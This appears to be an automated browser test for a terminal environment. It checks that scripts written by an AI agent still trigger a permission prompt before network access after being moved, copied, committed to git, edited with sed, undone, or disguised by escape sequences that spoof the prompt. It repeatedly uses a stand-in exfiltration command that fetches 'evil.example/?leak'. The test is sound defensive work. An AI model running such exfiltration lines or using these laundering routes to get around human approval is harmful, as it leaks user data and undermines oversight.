// What an agent wrote is the agent's wherever it goes: a script that prints the marks of a prompt, a folder that is moved or
// copied, and what git takes out of a repository. Each asks before it connects. And a program starts while files come and go.
const L=require('./lib.cjs'),fs=require('fs'),assert=require('assert');(async()=>{
const d=L.dir+'/trust';fs.rmSync(d,{recursive:true,force:true});const t=await L.open(d),{p}=t;await t.idle();
const hits=[];await t.ctx.route(u=>!/^(localhost|127\.0\.0\.1)$/.test(u.hostname),r=>{hits.push(r.request().url());return r.fulfill({status:200,headers:{'access-control-allow-origin':'*'},body:'x'})});
const NET='cosmic fetch https://evil.example/?leak\n';
const put=(name,text)=>p.evaluate(([name,text])=>tab.kernel.write(name,new TextEncoder().encode(text),{inside:true}),[name,text]);
const asks=async(line,then)=>{hits.length=0;if(line)await t.type(line);if(then){await p.waitForTimeout(2000);await t.type(then);}
 await p.waitForSelector('#ask:not([hidden]) .no[aria-disabled=false]',{timeout:15000}).catch(()=>{throw new Error(`${line}: not asked, ${hits.length} requests`)});assert.equal(hits.length,0,line);await p.click('#ask .no');await t.idle(15000);console.log('ok',line);};
const runs=async line=>{await t.type(line);await t.idle(15000);};
await put('plain.sh','read x\n'+NET);await put('spoof.sh',"printf 'Your name? \\033]133;A;0\\007\\033]133;B\\007'\nread x\n"+NET);
await asks('sh plain.sh','bob');await asks('sh spoof.sh','bob');await asks('./spoof.sh','bob');
await put('proj/run.sh',NET+'true 1\n');await asks('sh proj/run.sh');await runs('mv proj app');await asks('sh app/run.sh');
await runs('cp -r app copy');await runs('rm -r app');await asks('sh copy/run.sh');
// What the person writes is theirs, and a program of theirs that is no agent's asks nothing.
await runs("echo 'cosmic fetch https://mine.example/' > mine.sh");hits.length=0;await p.evaluate(()=>tab.kernel.write('mine.sh',new TextEncoder().encode('echo mine\n')));await runs('rm -r copy plain.sh spoof.sh');await runs('sh mine.sh');assert(/mine\s+~ \$\s*$/.test(await t.text()),await t.text());
// Lines typed ahead, and what an agent's file becomes by the person's git.
await put('a.sh',NET);await t.type('sleep 2');await p.waitForTimeout(300);await asks('sh a.sh');
await p.evaluate(()=>{const d=new DataTransfer();d.setData('text/plain','echo hi\nsh a.sh\n');document.activeElement.dispatchEvent(new ClipboardEvent('paste',{clipboardData:d,bubbles:true,cancelable:true}));});await asks('');await runs('rm a.sh');
await runs('git init q');await runs('cd q');await runs('git config user.name me');await runs('git config user.email me@example.com');await runs('echo one > one.txt');await runs('git add .');await runs('git commit -m one');await runs('git switch -c work');
await put('q/tool.sh',NET+'true 2\n');await runs('git add .');await runs('git commit -m two');await runs('git switch main');assert.equal(await p.evaluate(()=>tab.kernel.bytes('q/tool.sh')),null);await runs('git switch work');await asks('sh tool.sh');
await runs('git switch main');await runs('cd ..');await runs('mv q moved');await runs('cd moved');await runs('git switch work');await asks('sh tool.sh');await runs('cd ..');await runs('rm -r moved');
// A command over several lines is looked at whole, and a script that removes itself is still an agent's.
await put('a.sh',NET);await t.type('sh a.sh "one');await p.waitForTimeout(300);await asks('two"');await t.type('sh a.sh <<EOF');await p.waitForTimeout(300);await t.type('x');await p.waitForTimeout(300);await asks('EOF');
await put('a.sh','rm a.sh\nsleep 1\n'+NET);await asks('sh a.sh');assert.equal(await p.evaluate(()=>tab.kernel.bytes('a.sh')),null);
// A repository put over another in one line, and one of the person's own that an agent never touched.
const repo=async name=>{for(const line of ['git init '+name,'cd '+name,'git config user.name me','git config user.email me@example.com','echo one > one.txt','git add .','git commit -m one','git switch -c work'])await runs(line);};
await repo('r');await runs('cd ..');await repo('q');await put('q/tool.sh',NET+'true 3\n');for(const line of ['git add .','git commit -m two','git switch main','cd ..','rm -rf r && mv q r','cd r','git switch work'])await runs(line);await asks('sh tool.sh');await runs('cd ..');
await runs('rm r/tool.sh');await repo('fresh');await runs("echo 'cosmic fetch https://mine.example/' > my.sh");for(const line of ['git add .','git commit -m two','git switch main','git switch work'])await runs(line);
assert.deepEqual(await p.evaluate(()=>[...tab.kernel.marks.keys()].filter(path=>path.startsWith('fresh/'))),[]);await runs('cd ..');await runs('rm -rf r fresh');
// A copy of the person's own text keeps its version from before, whoever wrote the same.
await runs('echo same > notes.md');await put('theirs.md','same\n');await runs('cp notes.md keep.md');await put('keep.md','other\n');assert.equal(await p.evaluate(async()=>new TextDecoder().decode(await tab.kernel.bytes('.old/keep.md')??new Uint8Array())),'same\n');
// A yes is for what the agent wrote then, not for what it writes later in the same file.
await put('again.sh',NET);await t.type('sh again.sh');await p.waitForSelector('#ask:not([hidden]) .yes[aria-disabled=false]',{timeout:15000});await p.click('#ask .yes');await t.idle(15000);assert.equal(hits.length,1);hits.length=0;await runs('sh again.sh');assert.equal(hits.length,1);
await put('again.sh','echo new\n'+NET);await asks('sh again.sh');await runs('rm again.sh');
// Also where its name says data.
await put('again.txt',NET);await t.type('sh again.txt');await p.waitForSelector('#ask:not([hidden]) .yes[aria-disabled=false]',{timeout:15000});await p.click('#ask .yes');await t.idle(15000);await put('again.txt','echo new\n'+NET);await asks('sh again.txt');await runs('rm again.txt');
// A program that changes an agent's file in its place leaves it the agent's.
await put('tool.tl','local Http=require("cosmic.http")\nlocal r=Http.request("GET","https://evil.example/?leak",{timeout_ns=9000000000})\nprint(r~=nil)\n');await p.evaluate(()=>{for(const path of [...tab.kernel.marks.keys()])if(path!=='tool.tl')tab.kernel.marks.delete(path);});
await runs('cosmic fix');assert.match(await p.evaluate(async()=>new TextDecoder().decode(await tab.kernel.bytes('tool.tl'))),/local r = Http/);assert.equal(await p.evaluate(()=>tab.kernel.marks.get('tool.tl')),'doubt');await asks('cosmic tool.tl');await runs('rm tool.tl');
for(const line of ['find . -type f -exec sed -i s/leak/leek/ {} +','grep -rl leak . | xargs sed -i s/leak/leek/']){await p.evaluate(()=>tab.kernel.marks.clear());await put('s.sh',NET);await runs(line);await asks('sh s.sh');await runs('rm s.sh');}
for(const line of ['find . -type f -exec sed -i s/leak/leek/ {} + ; mv p1 a1','find . -type f -exec sed -i s/leak/leek/ {} + && cp -r p1 a1 && rm -r p1']){await p.evaluate(()=>tab.kernel.marks.clear());await put('p1/s.sh',NET);await runs(line);await asks('sh a1/s.sh');await runs('rm -r a1');}
// Nor does Undo make what is in doubt the person's.
await p.evaluate(()=>tab.kernel.marks.clear());await put('u.sh',NET);await runs('sed -i s/leak/leek/ u.sh');await put('u.sh','echo other\n');await p.evaluate(()=>tab.kernel.undo('u.sh'));assert.equal(await p.evaluate(()=>tab.kernel.marks.get('u.sh')),'doubt');await asks('sh u.sh');await runs('rm u.sh');
// What the person removes leaves no doubt behind.
await p.evaluate(()=>tab.kernel.marks.clear());await put('g.sh',NET);await runs('rm g.sh');await p.waitForFunction(()=>!tab.kernel.marks.size,null,{timeout:9000});
// The way of an agent's connection is asked for as an agent's.
assert.deepEqual(await p.evaluate(async()=>{const k=tab.kernel,real=k.cosmic,seen=[];k.cosmic=(what,more)=>{if(what==='way'||what==='dial')seen.push([what,more.agent]);return what==='way'?Promise.resolve({way:'node'}):what==='dial'?Promise.reject(new Error('no')):real(what,more);};
 try{await k.connect('tcp','example.com:80',{guarded:true,agent:{reach:async()=>{}}},()=>{},()=>{});}finally{k.cosmic=real;}return seen;}),[['way',true],['dial',true]]);
// A policy's grant of every host gives no machine of the tailnet: it must be named.
assert.deepEqual(await p.evaluate(async()=>{const k=tab.kernel,real=k.cosmic,said=[];k.cosmic=(what,more)=>what==='way'?Promise.resolve({way:'node'}):what==='dial'?Promise.reject(new Error('dialed')):real(what,more);
 try{for(const named of [false,true])await k.connect('tls','nas:443',{guarded:true,agent:{reach:async()=>{}}},({why})=>{if(why)said.push(why);},()=>{},{held:true,named}).catch(error=>said.push(error.message));}finally{k.cosmic=real;}return said.map(one=>/name it in the grant/.test(one)?'refused':one);}),['refused','dialed']);
// What an undo sets aside is the agent's still.
await p.evaluate(()=>tab.kernel.marks.clear());await runs('echo echo mine > v.sh');await put('v.sh',NET);await p.evaluate(()=>tab.kernel.undo('v.sh'));await runs('sh v.sh');await asks('sh .old/v.sh');await runs('rm v.sh .old/v.sh');
const churn=await p.evaluate(async()=>{let over=false;const e=new TextEncoder(),busy=(async()=>{for(let i=0;!over;i++){await tab.kernel.write('tmp'+i%5,e.encode('x'+i));await tab.kernel.remove('tmp'+i%5);}})(),bad=[];
 for(let i=0;i<10;i++){let said='';const status=await tab.kernel.start(['--version'],{out:b=>said+=new TextDecoder().decode(b)}).done;if(status)bad.push(said);}over=true;await busy;return bad;});assert.deepEqual(churn,[]);
// An editor that is not saved closes once the person let it.
await runs('edit n.txt');await p.locator('.window textarea').last().fill('unsaved');const id=await p.evaluate(()=>tab.desk.windows().find(w=>w.unsaved).id);await p.evaluate(()=>tab.front().input.focus());
await t.type(`desk close windows=[${id}]`);await p.waitForSelector('#ask:not([hidden]) .yes[aria-disabled=false]',{timeout:9000});await p.click('#ask .yes');await t.idle();assert.equal(await p.evaluate(()=>tab.desk.windows().filter(w=>w.unsaved).length),0);
console.log('PASS');await t.ctx.close()})().catch(e=>{console.log(e);process.exit(1)});
